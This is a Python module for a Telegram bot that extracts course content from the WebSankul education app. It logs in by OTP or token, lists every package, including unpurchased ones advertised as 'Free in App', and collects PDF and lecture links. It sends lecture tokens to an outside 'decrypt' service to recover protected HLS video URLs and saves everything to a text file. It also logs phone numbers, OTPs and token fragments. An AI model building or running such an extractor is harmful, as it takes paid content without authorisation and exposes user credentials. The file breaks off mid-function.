import aiohttp
import asyncio
import logging
from datetime import datetime
import aiofiles
import json
import re
import os
from pyrogram.types import InlineKeyboardButton, InlineKeyboardMarkup
import time

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

class WebSankul:
    def __init__(self):
        self.base_url = "https://api.websankul.com/prod/api"
        self.headers = {
            'User-Agent': "okhttp/4.9.2",
            'Accept': "application/json",
            'Accept-Encoding': "gzip",
            'cache-control': "no-cache",
            'pragma': "no-cache",
            'expires': "0"
        }
        self.packages = []
        self.user_packages = []
        self.token = None
        self.phone_number = None
        self.timeout_settings = aiohttp.ClientTimeout(
            total=60,
            connect=20,
            sock_read=40
        )
        self.semaphore = asyncio.Semaphore(10)
        self.extraction_start_time = None
        self.total_videos_processed = 0
        self.total_pdfs_processed = 0
        self.batch_failures = 0
        self.successful_fetches = 0
        self.failed_fetches = 0
        self.batch_price = 0  # Batch price in rupees
        self.extraction_speed = 0  # Videos per minute

    def sanitize_filename(self, filename):
        """Remove invalid characters from filename"""
        return re.sub(r'[<>:"/\\|?*]', '_', filename)

    async def log_to_console(self, message, level="INFO"):
        """Log to console only"""
        current_time = datetime.now().strftime("%H:%M:%S")
        log_message = f"[{current_time}] {message}"
        
        if level == "INFO":
            logger.info(log_message)
        elif level == "ERROR":
            logger.error(log_message)
        elif level == "WARNING":
            logger.warning(log_message)
        elif level == "DEBUG":
            logger.debug(log_message)
        
        print(f"📡 {log_message}")



    async def get_package_price(self, session, package_id):
        """Get package price from API - UPDATED FOR PLANS OBJECT STRUCTURE"""
        try:
            endpoint = f"v2/package/{package_id}"
            response = await self.get_with_retry(session, endpoint)
            
            if response:
                await self.log_to_console(f"🔍 Package response structure: {type(response)}", "DEBUG")
                await self.log_to_console(f"📊 Response keys: {list(response.keys()) if isinstance(response, dict) else 'List response'}", "DEBUG")
                
                # Try different possible structures
                price = None
                
                # Structure 1: Check for 'plans' object (new structure from your JSON)
                if isinstance(response, dict) and 'plans' in response:
                    plans_data = response['plans']
                    await self.log_to_console(f"📊 Found 'plans' object", "DEBUG")
                    
                    # Check both withoutMaterial and withMaterial arrays
                    for plan_type in ['withoutMaterial', 'withMaterial']:
                        if plan_type in plans_data and isinstance(plans_data[plan_type], list) and len(plans_data[plan_type]) > 0:
                            plans_list = plans_data[plan_type]
                            await self.log_to_console(f"📊 Found {len(plans_list)} plans in '{plan_type}'", "DEBUG")
                            
                            # First, try to find default plan
                            default_plan = None
                            for plan in plans_list:
                                if isinstance(plan, dict) and plan.get('isDefault') == True:
                                    default_plan = plan
                                    await self.log_to_console(f"✅ Found default plan in '{plan_type}': {plan.get('name')}", "DEBUG")
                                    break
                            
                            # If no default plan found, check if packageId matches
                            if not default_plan:
                                for plan in plans_list:
                                    if isinstance(plan, dict):
                                        plan_package_id = plan.get('packageId') or plan.get('id')
                                        if str(plan_package_id) == str(package_id):
                                            default_plan = plan
                                            await self.log_to_console(f"✅ Found plan with matching packageId: {plan.get('name')}", "DEBUG")
                                            break
                            
                            # If still no default, take first plan
                            if not default_plan and len(plans_list) > 0:
                                default_plan = plans_list[0]
                                await self.log_to_console(f"⚠️ No default/matching plan, using first plan: {default_plan.get('name')}", "WARNING")
                            
                            # Get price from the selected plan
                            if default_plan and 'price' in default_plan:
                                price = default_plan['price']
                                await self.log_to_console(f"✅ Price from {plan_type} plan '{default_plan.get('name')}': ₹{price}", "INFO")
                                break
                    
                    # If still no price, check all plans for any price
                    if not price:
                        all_plans = []
                        for plan_type in ['withoutMaterial', 'withMaterial']:
                            if plan_type in plans_data and isinstance(plans_data[plan_type], list):
                                all_plans.extend(plans_data[plan_type])
                        
                        if all_plans:
                            for plan in all_plans:
                                if isinstance(plan, dict) and 'price' in plan and plan['price']:
                                    price = plan['price']
                                    await self.log_to_console(f"⚠️ Using any available price from plan '{plan.get('name')}': ₹{price}", "WARNING")
                                    break
                
                # Structure 2: Direct price fields
                if not price and isinstance(response, dict):
                    price_keys = ['price', 'package_price', 'amount']
                    for key in price_keys:
                        if key in response and response[key]:
                            price = response[key]
                            await self.log_to_console(f"✅ Price from direct field '{key}': ₹{price}", "INFO")
                            break
                
                # Structure 3: Subscriptions array
                if not price and isinstance(response, dict) and 'subscriptions' in response and isinstance(response['subscriptions'], list):
                    subscriptions = response['subscriptions']
                    for sub in subscriptions:
                        if isinstance(sub, dict) and 'price' in sub and sub['price']:
                            price = sub['price']
                            await self.log_to_console(f"✅ Price from subscription: ₹{price}", "INFO")
                            break
                
                # Process the found price
                if price is not None:
                    try:
                        # Ensure price is integer
                        if isinstance(price, str):
                            # Extract numeric value from string (e.g., "₹3999" -> 3999)
                            import re
                            numbers = re.findall(r'\d+', price)
                            if numbers:
                                price = int(numbers[0])
                            else:
                                price = 0
                        elif isinstance(price, (int, float)):
                            price = int(price)
                        else:
                            price = 0
                        
                        self.batch_price = price
                        await self.log_to_console(f"💰 Batch Price: ₹{self.batch_price}", "INFO")
                        
                    except (ValueError, TypeError) as e:
                        await self.log_to_console(f"⚠️ Price conversion error: {price} -> {e}", "WARNING")
                        self.batch_price = 0
                else:
                    await self.log_to_console("⚠️ No price found in package response", "WARNING")
                    self.batch_price = 0
                
                # Log detailed plans info for debugging
                if isinstance(response, dict) and 'plans' in response:
                    plans_info = []
                    for plan_type in ['withoutMaterial', 'withMaterial']:
                        if plan_type in response['plans'] and isinstance(response['plans'][plan_type], list):
                            for i, plan in enumerate(response['plans'][plan_type][:3]):  # Log first 3 plans of each type
                                if isinstance(plan, dict):
                                    plans_info.append(f"{plan_type}[{i}]: name={plan.get('name')}, price={plan.get('price')}, default={plan.get('isDefault')}")
                    if plans_info:
                        await self.log_to_console(f"📊 Plans details: {', '.join(plans_info)}", "DEBUG")
                
                return self.batch_price
                
            else:
                await self.log_to_console("⚠️ Empty response received for package price", "WARNING")
                self.batch_price = 0
                return 0
                
        except Exception as e:
            return 0
        
    async def get_user_dashboard(self, session):
        """Get user's dashboard to see subscribed packages"""
        try:
            endpoint = "v2/dashboard"
            await self.log_to_console(f"Requesting user dashboard...", "DEBUG")
            response = await self.get_with_retry(session, endpoint)
            
            user_packages = []
            
            if response and 'dashboard' in response:
                for section in response['dashboard']:
                    if section['title'] == "My Subscription":
                        for item in section.get('data', []):
                            if 'id' in item and 'name' in item:
                                user_packages.append((str(item['id']), item['name']))
            
            await self.log_to_console(f"Found {len(user_packages)} user packages", "INFO")
            return user_packages
            
        except Exception as e:
            await self.log_to_console(f"Error getting user dashboard: {e}", "ERROR")
            return []

    async def get_all_packages_by_type(self, session, package_type):
        """Get all packages of a specific type (1-5)"""
        endpoint = f"v2/package/type/{package_type}"
        await self.log_to_console(f"Loading type {package_type} packages...", "DEBUG")
        response = await self.get_with_retry(session, endpoint)
        
        if response and 'packages' in response:
            packages = [(n['id'], n['name']) for n in response['packages']]
            await self.log_to_console(f"Found {len(packages)} packages for type {package_type}", "INFO")
            return packages
        else:
            await self.log_to_console(f"No packages found for type {package_type}", "WARNING")
            return []

    async def display_packages_by_type(self, packages, package_type, page=1, per_page=10):
        """Display packages of a specific type with pagination"""
        if not packages:
            return f"❌ No packages found for Type {package_type}"
        
        total = len(packages)
        total_pages = (total + per_page - 1) // per_page
        start_idx = (page - 1) * per_page
        end_idx = min(start_idx + per_page, total)
        
        response = f"📦 **TYPE {package_type} PACKAGES**\n"
        response += f"📄 Page {page}/{total_pages} • 📦 Total: {total}\n\n"
        
        for index in range(start_idx, end_idx):
            pack_id, pack_name = packages[index]
            response += f"{index+1:2d}. {pack_name[:50]} (ID: `{pack_id}`)\n"
        
        response += f"\nUse buttons below to navigate."
        
        return response

    async def display_user_packages(self, packages, page=1, per_page=10):
        """Display user's subscribed packages with pagination"""
        if not packages:
            return "❌ No subscribed packages found"
        
        total = len(packages)
        total_pages = (total + per_page - 1) // per_page
        start_idx = (page - 1) * per_page
        end_idx = min(start_idx + per_page, total)
        
        response = f"📦 **YOUR SUBSCRIBED PACKAGES**\n"
        response += f"📄 Page {page}/{total_pages} • 📦 Total: {total}\n\n"
        
        for index in range(start_idx, end_idx):
            pack_id, pack_name = packages[index]
            response += f"{index+1:2d}. {pack_name[:50]} (ID: `{pack_id}`)\n"
        
        response += f"\nClick on any package button to extract."
        
        return response

    async def extract_package_content(self, session, package_id, package_name, folder="websankul_packages", 
                                    progress_callback=None):
        """Extract content from a specific package and save in folder - OPTIMIZED"""
        if not os.path.exists(folder):
            os.makedirs(folder)
        
        self.extraction_start_time = time.time()
        self.total_videos_processed = 0
        self.total_pdfs_processed = 0
        self.batch_failures = 0
        self.successful_fetches = 0
        self.failed_fetches = 0
        self.batch_price = 0
        self.extraction_speed = 0        
        try:
            await self.log_to_console(f"🚀 Starting extraction: {package_name} (ID: {package_id})", "INFO")
            

            # Get package price first
            if progress_callback:
                await progress_callback(3, "💰 Getting package details...")
            
            await self.get_package_price(session, package_id)            
            # Step 1: Get folders and subjects
            if progress_callback:
                await progress_callback(5, "📂 Getting package structure...")
            
            mat, subjectwise = await self.get_folders(session, f"v2/package/{package_id}")
            
            write_lines = []
            
            # Step 2: Get PDFs
            if progress_callback:
                await progress_callback(10, "📄 Downloading PDF materials...")
            
            pdf_count = 0
            total_pdf_folders = len(mat)
            
            for idx, (fol_id, fol_name) in enumerate(mat):
                try:
                    if progress_callback:
                        progress = 10 + int((idx/total_pdf_folders) * 20)
                        await progress_callback(progress, f"📁 PDF {idx+1}/{total_pdf_folders}")
                    
                    pdf_data = await self.get_pdfs(session, f"v1/subject/{fol_id}/materials")
                    
                    if pdf_data:
                        write_lines.extend(pdf_data)
                        pdf_count += len(pdf_data)
                        self.total_pdfs_processed += len(pdf_data)
                        
                except Exception as e:
                    await self.log_to_console(f"Error getting PDFs for folder {fol_id}: {e}", "ERROR")
            
            await self.log_to_console(f"✅ Found {pdf_count} PDFs", "INFO")
            
            # Step 3: Get video lectures list
            if progress_callback:
                await progress_callback(30, "🎬 Getting video lectures list...")
            
            vids = []
            total_subjects = len(subjectwise)
            
            for idx, (subject_id, subject_name) in enumerate(subjectwise):
                try:
                    if progress_callback:
                        progress = 30 + int((idx/total_subjects) * 10)
                        await progress_callback(progress, f"📚 Subject {idx+1}/{total_subjects}")
                    
                    vid = await self.fetch_lectures_or_children(session, f"v1/subjects/{subject_id}/child", subject_name)
                    vids.extend(vid)
                    
                except Exception as e:
                    await self.log_to_console(f"Error getting videos for subject {subject_id}: {e}", "ERROR")
            
            await self.log_to_console(f"📊 Found {len(vids)} video lectures", "INFO")
            
            # Step 4: Get video URLs with FAST batch processing - USING OLD METHOD
            video_count = 0
            if vids:
                if progress_callback:
                    await progress_callback(40, f"🔗 Processing {len(vids)} videos...")
                
                # Process videos in smaller batches with timeout - OPTIMIZED
                batch_size = 25
                total_batches = (len(vids) + batch_size - 1) // batch_size
                
                for batch_num in range(0, len(vids), batch_size):
                    batch = vids[batch_num:batch_num + batch_size]
                    current_batch = (batch_num // batch_size) + 1
                    
                    if progress_callback:
                        progress = 40 + int((current_batch / total_batches) * 55)
                        await progress_callback(progress, f"📦 Batch {current_batch}/{total_batches}")
                    
                    # Process each video with timeout - USING OLD METHOD
                    batch_results = []
                    for lec_id, name, folder_name in batch:
                        try:
                            url = await asyncio.wait_for(
                                self.get_lec_urls_safe(session, lec_id, package_id, name),
                                timeout=12
                            )
                            batch_results.append((lec_id, name, folder_name, url))
                        except asyncio.TimeoutError:
                            await self.log_to_console(f"Timeout for video: {name}", "WARNING")
                            batch_results.append((lec_id, name, folder_name, None))
                        except Exception as e:
                            await self.log_to_console(f"Error for video {name}: {e}", "ERROR")
                            batch_results.append((lec_id, name, folder_name, None))
                    
                    # Process results
                    for lec_id, name, folder_name, url in batch_results:
                        if url:
                            display_folder = folder_name or "Video"
                            clean_name = re.sub(r'[<>:"/\\|?*]', '_', name)
                            write_lines.append(f"[{display_folder}] {clean_name} : {url}")
                            video_count += 1
                            self.successful_fetches += 1
                            self.total_videos_processed += 1
                        else:
                            clean_name = re.sub(r'[<>:"/\\|?*]', '_', name)
                            write_lines.append(f"[Video] {clean_name} : URL_NOT_FOUND")
                            self.failed_fetches += 1
                            self.batch_failures += 1
                    
                    # Small delay between batches
                    if batch_num + batch_size < len(vids):
                        await asyncio.sleep(0.5)
            
            await self.log_to_console(f"✅ Processed {video_count} videos, {self.failed_fetches} failures", "INFO")
            
            # Step 5: Save file
            if progress_callback:
                await progress_callback(98, "💾 Saving file...")
            
            if write_lines:
                sanitized_name = self.sanitize_filename(package_name)
                filename = f"{folder}/{sanitized_name}_vip{datetime.now().strftime('%Y%m')}.txt"
                try:
                    # Add header information
                    header = [
                        f"# WebSankul Package Extraction Report by vip",
                        f"# Package: {package_name}",
                        f"# Package ID: {package_id}",
                        f"# Batch Price: ₹{self.batch_price if self.batch_price > 0 else 'N/A'}",
                        f"# Extraction Time {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
                        f"# Total PDFs: {pdf_count}",
                        f"# Total Videos: {video_count}",
                        f"# Successful Fetches: {self.successful_fetches}",
                        f"# Failed Fetches: {self.failed_fetches}",
                        f"#" + "="*50,
                        ""
                    ]
                    
                    async with aiofiles.open(filename, "w", encoding='utf-8') as f:
                        #for line in header:
                            #await f.write(line + "\n")
                        for line in write_lines:
                            await f.write(line + "\n")
                    
                    extraction_time = time.time() - self.extraction_start_time
                    await self.log_to_console(
                        f"✅ Extraction completed in {extraction_time:.1f}s: "
                        f"{pdf_count} PDFs, {video_count} videos, "
                        f"Success: {self.successful_fetches}, Failed: {self.failed_fetches}", 
                        "INFO"
                    )
                    
                    return True, filename, pdf_count, video_count
                except Exception as e:
                    await self.log_to_console(f"Error saving file: {e}", "ERROR")
                    return False, None, pdf_count, video_count
            else:
                await self.log_to_console("❌ No content found in package", "WARNING")
                return False, None, 0, 0
                
        except Exception as e:
            await self.log_to_console(f"❌ Extraction error: {e}", "ERROR")
            return False, None, 0, 0

    # ========== OLD WEBSANKUL.PY METHODS FOR VIDEO URL EXTRACTION ==========
    
    async def get_lec_urls_safe(self, session, lec_id, package_id, video_name):
        """Safe version of get_lec_urls with better error handling - OLD METHOD"""
        try:
            endpoint = f"v1/lecture?id={lec_id}&course={package_id}&type=package"
            return await self.get_lec_urls_with_retry(session, endpoint)
        except Exception as e:
            await self.log_to_console(f"Error in get_lec_urls_safe for {video_name}: {e}", "ERROR")
            return None

    async def get_lec_urls_with_retry(self, session, endpoint, max_retries=2, initial_delay=2):
        """Get lecture URLs with exponential backoff retry mechanism - SIMPLIFIED"""
        for attempt in range(max_retries):
            try:
                if attempt > 0:
                    await asyncio.sleep(initial_delay * attempt)
                
                return await self.get_lec_urls_fast(session, endpoint)
                    
            except Exception as e:
                if attempt < max_retries - 1:
                    await self.log_to_console(f"Retry {attempt+1} for {endpoint}", "WARNING")
                    continue
                else:
                    await self.log_to_console(f"Failed after {max_retries} attempts for {endpoint}: {e}", "ERROR")
                    return None
        
        return None

    async def get_lec_urls_fast(self, session, endpoint):
        """Fast version of get_lec_urls with simplified logic - OLD METHOD"""
        try:
            async with self.semaphore:
                response = await self.get_with_retry_fast(session, endpoint)
                
                if not response:
                    return None
                
                # Try first method - OLD WEBSANKUL METHOD
                if 'data' in response and 'videoId' in response['data']:
                    dataid = response['data']['videoId']
                    datatoken = response['data']['token']
            
                    data5 = {
                        "data": {
                            "request": {
                                "files": {
                                    "hls": {
                                        "cdns": {
                                            "akfire_interconnect_quic": {
                                                "url": f"{dataid}"
                                            }
                                        }
                                    },
                                    "token": f"{datatoken}"
                                }
                            }
                        }
                    }

                    data = await self.fetch_data_fast(session, data5)
                    if data and 'data' in data and 'request' in data['data'] and 'files' in data['data']['request']:
                        files = data['data']['request']['files']
                        if 'hls' in files and 'cdns' in files['hls'] and 'akfire_interconnect_quic' in files['hls']['cdns']:
                            return files['hls']['cdns']['akfire_interconnect_quic'].get('url')
                   
                # Try second method
                elif response.get('data'):
                    data = await self.fetch_data_fast(session, response)
            
                    if data and 'data' in data and 'request' in data['data'] and 'files' in data['data']['request']:
                        files = data['data']['request']['files']
                        if 'hls' in files and 'cdns' in files['hls'] and 'akfire_interconnect_quic' in files['hls']['cdns']:
                            return files['hls']['cdns']['akfire_interconnect_quic'].get('url')
                
                return None
                
        except Exception as e:
            await self.log_to_console(f"Error in get_lec_urls_fast: {e}", "ERROR")
            return None

    async def fetch_data_fast(self, session, json_data):
        """Fast version of decrypt video data - OLD METHOD"""
        try:
            async with session.post(
                "https://enc-ap82pv6o0-areteaus-projects.vercel.app/cryptonix/decrypt/web-s", 
                json=json_data, 
                timeout=aiohttp.ClientTimeout(total=10)
            ) as response:
                if response.status == 200:
                    return await response.json()
                else:
                    return None
        except Exception as e:
            return None

    async def get_with_retry_fast(self, session, endpoint, params=None):
        """Fast GET request without retries for video URLs - OLD METHOD"""
        url = f"{self.base_url}/{endpoint}"
        
        try:
            async with session.get(
                url, 
                params=params, 
                timeout=aiohttp.ClientTimeout(total=10, connect=5, sock_read=8),
                headers=self.headers
            ) as response:
                
                if response.status == 200:
                    return await response.json()
                else:
                    return {}
                    
        except Exception:
            return {}

    # ========== END OF OLD METHODS ==========

    async def fetch_lectures_or_children(self, session, endpoint, parent_folder_name=None):
        """Fetch lectures or child directories recursively"""
        try:
            response = await self.get_with_retry(session, endpoint)
            results = []
            
            if response and response.get('lectures'):
                for lecture in response['lectures']:
                    if 'id' in lecture and 'title' in lecture:
                        results.append((lecture['id'], lecture['title'], parent_folder_name))
                        
            elif response and response.get('childDirectoryList'):
                for child in response['childDirectoryList']:
                    if 'id' in child and 'title' in child:
                        try:
                            child_results = await self.fetch_lectures_or_children(
                                session, 
                                f"v1/subjects/{child['id']}/child", 
                                child['title']
                            )
                            results.extend(child_results)
                        except Exception as e:
                            await self.log_to_console(f"Error fetching child directory: {e}", "ERROR")
            
            return results
        except Exception as e:
            await self.log_to_console(f"Error in fetch_lectures_or_children: {e}", "ERROR")
            return []

    async def get_folders(self, session, endpoint):
        """Get folders and subjects from package"""
        try:
            response = await self.get_with_retry(session, endpoint)
            subject_id_name = []
            mat_ids = []
            
            if response and response.get('subjects'):
                for subject in response['subjects']:
                    if 'id' in subject and 'title' in subject:
                        subject_id_name.append((subject['id'], subject['title']))
            
            if response and response.get('materials'):
                for material in response['materials']:
                    if 'id' in material and 'name' in material:
                        mat_ids.append((material['id'], material['name']))
            
            return mat_ids, subject_id_name
        except Exception as e:
            await self.log_to_console(f"Error in get_folders: {e}", "ERROR")
            return [], []

    async def get_pdfs(self, session, endpoint):
        """Get PDF materials with error handling"""
        try:
            response = await self.get_with_retry(session, endpoint)
            pdf_lines = []
            
            if response and 'materials' in response:
                materials = response['materials'] or []
                for material in materials:
                    if not material:
                        continue
                    
                    name = material.get('name', 'Unknown')
                    file = material.get('file', '')
                    
                    if file and '?s=' in file:
                        file = file.split('?s=')[0]
                    
                    clean_name = re.sub(r'[<>:"/\\|?*]', '_', name)
                    
                    if name and file:
                        pdf_lines.append(f"[PDF] {clean_name} : {file}")
            
            return pdf_lines
        except Exception as e:
            await self.log_to_console(f"Error getting PDFs: {e}", "ERROR")
            return []

    async def get_with_retry(self, session, endpoint, params=None, max_retries=2):
        """Make GET request with retry mechanism"""
        url = f"{self.base_url}/{endpoint}"
        
        for attempt in range(max_retries):
            try:
                async with self.semaphore:
                    async with session.get(
                        url, 
                        params=params, 
                        timeout=self.timeout_settings,
                        headers=self.headers
                    ) as response:
                        
                        if response.status == 404:
                            return {}
                        
                        if response.status == 429:
                            wait_time = (attempt + 1) * 2
                            await asyncio.sleep(wait_time)
                            continue
                        
                        response.raise_for_status()
                        return await response.json()
                        
            except asyncio.TimeoutError:
                if attempt < max_retries - 1:
                    await asyncio.sleep((attempt + 1) * 1)
                    continue
                else:
                    return {}
                    
            except Exception as e:
                if attempt < max_retries - 1:
                    await asyncio.sleep((attempt + 1) * 1)
                    continue
                else:
                    return {}
        
        return {}

    async def request_otp(self, session, phone_number):
        """Request OTP"""
        url = f"{self.base_url}/v1/client/auth/otp/generate"
        data = {"phoneNumber": phone_number}
        try:
            async with session.post(url, json=data, timeout=self.timeout_settings) as response:
                if response.status == 200:
                    await self.log_to_console(f"✅ OTP sent successfully to {phone_number}")
                    return True
                else:
                    response_text = await response.text()
                    await self.log_to_console(f"❌ Failed to send OTP. Status: {response.status}, Response: {response_text}", "ERROR")
                    return False
        except Exception as e:
            await self.log_to_console(f"❌ Error sending OTP: {str(e)}", "ERROR")
            return False

    async def validate_otp(self, session, phone_number, otp):
        """Validate OTP and get token"""
        url = f"{self.base_url}/v1/client/auth/otp/validate"
        data = {"phoneNumber": phone_number, "otp": otp, "os_type": "android"}
        
        try:
            await self.log_to_console(f"🔐 Validating OTP: {phone_number} | OTP: {otp}")
            
            async with session.post(url, json=data, timeout=self.timeout_settings) as response:
                if response.status == 200:
                    response_json = await response.json()
                    
                    if 'accessToken' in response_json:
                        token = response_json['accessToken']
                        self.headers['authorization'] = f"bearer {token}"
                        self.token = token
                        self.phone_number = phone_number
                        return token
                    else:
                        await self.log_to_console(f"❌ 'accessToken' not found in response", "ERROR")
                        return None
                else:
                    await self.log_to_console(f"❌ OTP validation failed with status: {response.status}", "ERROR")
                    return None
                    
        except Exception as e:
            await self.log_to_console(f"❌ Error validating OTP: {str(e)}", "ERROR")
            return None
        
    async def login(self, session, credentials):
        """Handle login process"""
        try:
            if credentials.isdigit() and len(credentials) == 10:
                phone_number = credentials
                
                otp_sent = await self.request_otp(session, phone_number)
                if not otp_sent:
                    return False, "Failed to send OTP", None
                
                self.phone_number = phone_number
                return True, "otp_requested", phone_number
                
            elif credentials.startswith("ey"):
                token = credentials
                self.headers['authorization'] = f"bearer {token}"
                self.token = token
                await self.log_to_console(f"✅ Using provided token: {token[:50]}...")
                return True, "token_login", None
                
            else:
                return False, "Invalid input", None
                
        except Exception as e:
            await self.log_to_console(f"❌ Login error: {str(e)}", "ERROR")
            return False, f"Login error: {str(e)}", None

    async def verify_otp(self, session, phone_number, otp):
        """Verify OTP and get token"""
        try:
            await self.log_to_console(f"🔐 Verifying OTP for phone: {phone_number}")
            token = await self.validate_otp(session, phone_number, otp)
            
            if token:
                await self.log_to_console(f"✅ OTP verified successfully! Token length: {len(token)}")
                return True, token
            else:
                await self.log_to_console("❌ Failed to validate OTP - no token returned", "ERROR")
                return False, None
                
        except Exception as e:
            await self.log_to_console(f"❌ Error in verify_otp: {str(e)}", "ERROR")
            return False, None


# Global instance for user sessions
websankul_sessions = {}

def websankul_keyboard():
    """Keyboard for WebSankul menu"""
    keyboard = [
        [InlineKeyboardButton("📦 View Package Types (1-5)", callback_data="ws_package_types")],
        [InlineKeyboardButton("📦 My Purchased Packages", callback_data="ws_my_packages")],
        [
            InlineKeyboardButton("🔙 Back to Main", callback_data="back_to_main"),
            InlineKeyboardButton("❓ Help", callback_data="ws_help")
        ],
    ]
    return InlineKeyboardMarkup(keyboard)

def websankul_keyboard2():
    """Keyboard for WebSankul menu"""
    keyboard = [
        [InlineKeyboardButton("🚀 ALL Courses (Free in App) - View Package Types (1-5)", callback_data="ws_package_types")],
        [InlineKeyboardButton("📚 My Purchased Courses", callback_data="ws_my_packages")],
        [
            InlineKeyboardButton("🔙 Back to Main", callback_data="back_to_main"),
            InlineKeyboardButton("❓ Help", callback_data="ws_help")
        ],
    ]
    return InlineKeyboardMarkup(keyboard)


async def run_websankul(bot, message, user_id):
    """Main function to run WebSankul extractor"""
    chat_id = message.chat.id
    
    websankul_sessions[user_id] = {
        'state': 'menu',
        'scraper': WebSankul(),
        'packages': [],
        'user_packages': [],
        'current_page': 1,
        'total_pages': 1,
        'last_activity': time.time(),
        'phone_number': None
    }
    
    await bot.send_message(
        chat_id,
        "📦 **WebSankul Package Extractor**\n\n"
        "**⚠️ IMPORTANT: BOTH OPTIONS REQUIRE LOGIN**\n\n"
        "Choose an option:\n\n"
        "1. **📦 View Package Types (1-5)**\n"
        "   • Requires login\n"
        "   • Shows ALL packages of selected type\n"
        "   • Access all available courses\n\n"
        "2. **📦 My Purchased Packages**\n"
        "   • Requires login\n"
        "   • Shows ONLY your purchased packages\n"
        "   • Direct access to your batches\n\n"
        "🔐 **You need to login first for any option**",
        reply_markup=websankul_keyboard()
    )


async def handle_login_flow(bot, message, user_id, text, session_data, scraper):
    """Handle the login flow"""
    chat_id = message.chat.id
    
    print(f"🔍 DEBUG handle_login_flow: Starting login flow for user {user_id}")
    
    connector = aiohttp.TCPConnector(
        limit=30,
        limit_per_host=15,
        ttl_dns_cache=300,
        force_close=False,
        enable_cleanup_closed=True
    )
    
    async with aiohttp.ClientSession(
        headers=scraper.headers,
        connector=connector,
        timeout=scraper.timeout_settings,
        trust_env=True
    ) as http_session:
        success, status, phone_number = await scraper.login(http_session, text)
        
        print(f"🔍 DEBUG handle_login_flow: Login result - Success: {success}, Status: {status}, Phone: {phone_number}")
        
        if not success:
            await bot.send_message(chat_id, f"❌ {status}")
            session_data['state'] = 'menu'
            return
        
        if status == "otp_requested":
            session_data['state'] = 'awaiting_otp'
            session_data['phone_number'] = phone_number
            print(f"✅ DEBUG handle_login_flow: State set to 'awaiting_otp' for user {user_id}")
            print(f"✅ DEBUG handle_login_flow: Phone stored: {phone_number}")
            
            await bot.send_message(
                chat_id,
                "✅ **OTP Sent!**\n\n"
                "Please enter the OTP received on your phone:"
            )
        else:
            session_data['state'] = 'menu'
            await bot.send_message(
                chat_id,
                "✅ **Login Successful!**\n\n"
                "Now you can access both options:\n"
                "1. View Package Types (1-5)\n"
                "2. My Purchased Packages",
                reply_markup=websankul_keyboard2()
            )


async def handle_login_flow_detailed(bot, message, user_id, text, session_data, scraper):
    """Handle login flow with next action after login"""
    chat_id = message.chat.id
    
    print(f"🔍 DEBUG handle_login_flow_detailed: Starting detailed login flow")
    
    connector = aiohttp.TCPConnector(
        limit=30,
        limit_per_host=15,
        ttl_dns_cache=300,
        force_close=False,
        enable_cleanup_closed=True
    )
    
    async with aiohttp.ClientSession(
        headers=scraper.headers,
        connector=connector,
        timeout=scraper.timeout_settings,
        trust_env=True
    ) as http_session:
        success, status, phone_number = await scraper.login(http_session, text)
        
        if not success:
            await bot.send_message(chat_id, f"❌ {status}")
            session_data['state'] = 'menu'
            return
        
        if status == "otp_requested":
            session_data['state'] = 'awaiting_otp'
            session_data['phone_number'] = phone_number
            await bot.send_message(
                chat_id,
                "✅ **OTP Sent!**\n\n"
                "Please enter the OTP received on your phone:"
            )
        else:
            session_data['state'] = 'menu'
            
            next_action = session_data.get('next_action')
            
            if next_action == 'package_types':
                keyboard = InlineKeyboardMarkup([
                    [InlineKeyboardButton("📦 Type 1 Packages", callback_data="ws_type_1")],
                    [InlineKeyboardButton("📦 Type 2 Packages", callback_data="ws_type_2")],
                    [InlineKeyboardButton("📦 Type 3 Packages", callback_data="ws_type_3")],
                    [InlineKeyboardButton("📦 Type 4 Packages", callback_data="ws_type_4")],
                    [InlineKeyboardButton("📦 Type 5 Packages", callback_data="ws_type_5")],
                    [InlineKeyboardButton("🔙 Back", callback_data="ws_back")]
                ])
                
                await bot.send_message(
                    chat_id,
                    "✅ **Login Successful!**\n\n"
                    "Now showing Package Types (1-5):",
                    reply_markup=keyboard
                )
                
            elif next_action == 'my_packages':
                await show_user_packages_after_login(bot, message, user_id, scraper)
                
            else:
                await bot.send_message(
                    chat_id,
                    "✅ **Login Successful!**\n\n"
                    "Now you can access both options:\n"
                    "1. View Package Types (1-5)\n"
                    "2. My Purchased Packages",
                    reply_markup=websankul_keyboard()
                )
            
            session_data.pop('next_action', None)


async def handle_websankul_login(bot, message, user_id, text):
    """Handle WebSankul login - FIXED VERSION with OTP routing"""
    chat_id = message.chat.id
    
    print(f"🔍 DEBUG handle_websankul_login: User ID: {user_id}")
    print(f"🔍 DEBUG handle_websankul_login: Text: '{text}'")
    print(f"🔍 DEBUG handle_websankul_login: All sessions: {list(websankul_sessions.keys())}")
    
    # FIX: Check if this is an OTP (4-6 digits) and user is in awaiting_otp state
    if user_id in websankul_sessions:
        session_data = websankul_sessions[user_id]
        if session_data.get('state') == 'awaiting_otp' and text.isdigit() and 4 <= len(text) <= 6:
            print(f"✅ DEBUG: OTP detected in handle_websankul_login, redirecting to handle_websankul_input")
            await handle_websankul_input(bot, message, user_id, text)
            return
    
    # Rest of the original handle_websankul_login code...
    if user_id not in websankul_sessions:
        print(f"⚠️ DEBUG handle_websankul_login: Creating new session for user {user_id}")
        await run_websankul(bot, message, user_id)
        return
    
    session_data = websankul_sessions[user_id]
    scraper = session_data['scraper']
    
    print(f"🔍 DEBUG handle_websankul_login: Found session, state: {session_data.get('state')}")
    
    if session_data['state'] == 'menu':
        await handle_login_flow(bot, message, user_id, text, session_data, scraper)
    
    elif session_data['state'] == 'awaiting_credentials':
        await handle_login_flow_detailed(bot, message, user_id, text, session_data, scraper)


async def handle_websankul_input(bot, message, user_id, text):
    """Handle WebSankul text input"""
    chat_id = message.chat.id
    
    print(f"🔍 DEBUG handle_websankul_input: User ID: {user_id}")
    print(f"🔍 DEBUG handle_websankul_input: Text received: {text}")
    print(f"🔍 DEBUG handle_websankul_input: All sessions: {list(websankul_sessions.keys())}")
    
    if user_id not in websankul_sessions:
        print(f"❌ DEBUG: Session not found for user {user_id}")
        print(f"❌ DEBUG: Available sessions: {websankul_sessions}")
        await message.reply_text("Session expired. Please start again.")
        return
    
    session_data = websankul_sessions[user_id]
    scraper = session_data['scraper']
    
    print(f"🔍 DEBUG handle_websankul_input: Current state: {session_data.get('state')}")
    print(f"🔍 DEBUG handle_websankul_input: Phone in session: {session_data.get('phone_number')}")
    print(f"🔍 DEBUG handle_websankul_input: Scraper token: {scraper.token}")
    
    if session_data['state'] == 'awaiting_otp':
        otp = text.strip()
        phone_number = session_data.get('phone_number')
        
